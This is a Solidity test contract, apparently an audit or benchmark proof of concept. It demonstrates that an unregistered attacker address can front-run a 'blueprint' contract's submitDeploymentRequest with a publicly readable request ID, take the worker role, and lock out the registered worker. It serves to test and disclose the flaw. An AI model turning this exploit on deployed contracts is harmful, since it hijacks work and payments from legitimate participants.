// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_149_L14_r1 is ExhibitHarness {
    function _createRequest(address user, bytes32 pid) private returns (bytes32) {
        vm.prank(user);
        blueprint.createProjectIDAndDeploymentRequest(pid, "base64Proposal", "https://server.example");
        return blueprint.getLatestDeploymentRequestID(user);
    }

    function _claimData(bytes32 pid, bytes32 rid) private pure returns (bytes memory) {
        return abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid, rid);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address user = address(0xBEEF);
        address attacker = address(0xBAD);

        // Legitimate worker registers.
        vm.prank(workerAddress);
        blueprint.setWorkerPublicKey(hex"1234");

        bytes32 p1 = bytes32(uint256(1));
        bytes32 p2 = bytes32(uint256(2));

        bytes32 r1 = _createRequest(user, p1);
        bytes32 r2 = _createRequest(user, p2);

        // Before attack: legitimate worker can claim a fresh request.
        vm.prank(workerAddress);
        bool okBefore = _probe("workerClaim", address(blueprint), _claimData(p1, r1));
        assertTrue(okBefore, "legitimate claim before attack failed");

        // Attacker discovers requestID via public getter and claims it unregistered.
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(p2, r2);

        (, address assigned) = blueprint.requestDeploymentStatus(r2);
        assertEq(assigned, attacker, "attacker was not assigned as worker");

        // After attack: legitimate worker cannot claim the fresh request.
        vm.prank(workerAddress);
        bool okAfter = _probe("workerClaim", address(blueprint), _claimData(p2, r2));
        assertFalse(okAfter, "legitimate claim after attack unexpectedly succeeded");
    }
}
